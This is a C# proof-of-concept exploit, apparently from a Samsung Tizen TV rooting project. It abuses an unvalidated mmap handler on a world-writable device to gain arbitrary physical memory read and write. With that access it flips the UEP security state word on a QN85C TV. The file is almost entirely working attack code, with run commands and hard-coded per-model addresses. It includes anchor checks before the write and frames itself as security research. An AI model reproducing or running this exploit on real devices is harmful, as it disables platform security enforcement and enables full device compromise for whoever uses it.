// UepFlip.cs - source of the payload/ trio shipped by tizen7-rooter.
// Derived from poc/UepFlip.cs of xxzyzxx/tizen-os-uep-bypass (the research
// repo that owns the truth), with fixes found by live check-only on a
// QN85C (Tizen 7, armv7l). Full fix list and build notes: docs/PAYLOAD.md.
// Built netcoreapp3.1 to match the TV's signed /usr/bin/dotnet runtime.

// UepFlip.cs -- compact proof-of-concept for the Samsung Tizen TV UEP
// state-word flip. Runs under Samsung's signed /usr/bin/dotnet on the TV
// (a managed assembly is data: no execve boundary is crossed, so the UEP
// exec wall does not apply).
//
// Primitive: /dev/sdp_pqe_fdet (mode 0666) whose mmap handler passes the
// user mmap offset straight to remap_pfn_range as the pfn, unvalidated --
// arbitrary physical memory R/W at page granularity.
//
// Build (host):  dotnet build -c Release
// Run (TV):      /usr/bin/dotnet UepFlip.dll read 20973700 24
//                /usr/bin/dotnet UepFlip.dll anchors 20973710
//                /usr/bin/dotnet UepFlip.dll flip 2097371C 0x1 0x0
//
// Addresses are per-kernel-image: the values below are the QN85C's
// (state word VA 0xC097371C = physical 0x2097371C). Derive per model as
// described in docs/STATE-WORD.md and always run `anchors` first.
using System;
using System.Globalization;
using System.Runtime.InteropServices;

internal static class UepFlip
{
    private const int ProtectRead = 1;
    private const int ProtectReadWrite = 3;
    private const int MapShared = 1;
    private const int SysMmap2Arm = 192;
    private const string Device = "/dev/sdp_pqe_fdet";

    // Expected neighborhood at the SFD/UEP config base, verified on QN85C.
    private const uint AnchorWord0 = 0xC0826364;
    private const uint AnchorWord1 = 0xC0826280;
    private const uint AnchorWord6 = 0x0000000A;

    [DllImport("libc", SetLastError = true)]
    private static extern int open(string path, int flags);

    [DllImport("libc", EntryPoint = "syscall", CallingConvention = CallingConvention.Cdecl, SetLastError = true)]
    private static extern IntPtr SyscallMmap2(int number, IntPtr address, UIntPtr length, int protection, int flags, int fileDescriptor, uint pageOffset);

    private static long Parse(string text)
    {
        return text.StartsWith("0x", StringComparison.OrdinalIgnoreCase)
            ? long.Parse(text.Substring(2), NumberStyles.HexNumber)
            : long.Parse(text);
    }

    private static IntPtr Map(int fd, ulong page, int protection)
    {
        return SyscallMmap2(SysMmap2Arm, IntPtr.Zero, new UIntPtr(4096), protection, MapShared, fd, unchecked((uint)(page >> 12)));
    }

    private static uint Word(IntPtr map, int byteOffset)
    {
        return (uint)Marshal.ReadInt32(map, byteOffset);
    }

    private static int Main(string[] args)
    {
        if (args.Length < 2)
        {
            Console.Error.WriteLine("usage: UepFlip read <phys> [words] | anchors <base-phys> | flip <phys> [expected] [replacement]");
            return 2;
        }

        int fd = open(Device, 2);
        if (fd < 0)
        {
            Console.Error.WriteLine("open failed errno={0}", Marshal.GetLastWin32Error());
            return 1;
        }

        if (args[0] == "anchors")
        {
            ulong basePhys = unchecked((ulong)Parse(args[1]));
            IntPtr map = Map(fd, basePhys & ~0xfffUL, ProtectRead);
            if (map == new IntPtr(-1))
            {
                Console.Error.WriteLine("mmap failed");
                return 1;
            }

            int off = checked((int)(basePhys & 0xfffUL));
            uint w0 = Word(map, off);
            uint w1 = Word(map, off + 4);
            uint w6 = Word(map, off + 0x18);
            uint state = Word(map, off + 0xC);
            Console.WriteLine("base: {0:x8} word0: {1:x8} word1: {2:x8} word6: {3:x8} state: {4:x8}",
                Parse(args[1]), w0, w1, w6, state);
            bool ok = w0 == AnchorWord0 && w1 == AnchorWord1 && w6 == AnchorWord6;
            Console.WriteLine(ok ? "ANCHORS OK -- state word is the 4th word (+0xC)" : "ANCHORS MISMATCH -- wrong model address or wrong displacement");
            return ok ? 0 : 1;
        }

        ulong phys = unchecked((ulong)Parse(args[1]));
        ulong page = phys & ~0xfffUL;
        int offset = checked((int)(phys - page));

        if (args[0] == "read")
        {
            int words = args.Length > 2 ? int.Parse(args[2], CultureInfo.InvariantCulture) : 24;
            IntPtr map = Map(fd, page, ProtectRead);
            if (map == new IntPtr(-1))
            {
                Console.Error.WriteLine("mmap failed");
                return 1;
            }

            for (int i = 0; i < words; i++)
            {
                Console.WriteLine("{0:x8}: {1:x8}", page + (ulong)(i * 4), Word(map, offset + i * 4));
            }

            return 0;
        }

        if (args[0] == "flip")
        {
            uint expected = args.Length > 2 ? unchecked((uint)Parse(args[2])) : 1u;
            uint replacement = args.Length > 3 ? unchecked((uint)Parse(args[3])) : 0u;
            IntPtr map = Map(fd, page, ProtectReadWrite);
            if (map == new IntPtr(-1))
            {
                Console.Error.WriteLine("mmap failed");
                return 1;
            }

            uint actual = Word(map, offset);
            Console.WriteLine("before: {0:x8} expected: {1:x8}", actual, expected);
            if (actual != expected)
            {
                Console.Error.WriteLine("refusing write: word is not the expected value");
                return 1;
            }

            Marshal.WriteInt32(map, offset, checked((int)replacement));
            Console.WriteLine("wrote: {0:x8} (volatile: re-arms at reboot)", replacement);
            return 0;
        }

        Console.Error.WriteLine("unknown mode: {0}", args[0]);
        return 2;
    }
}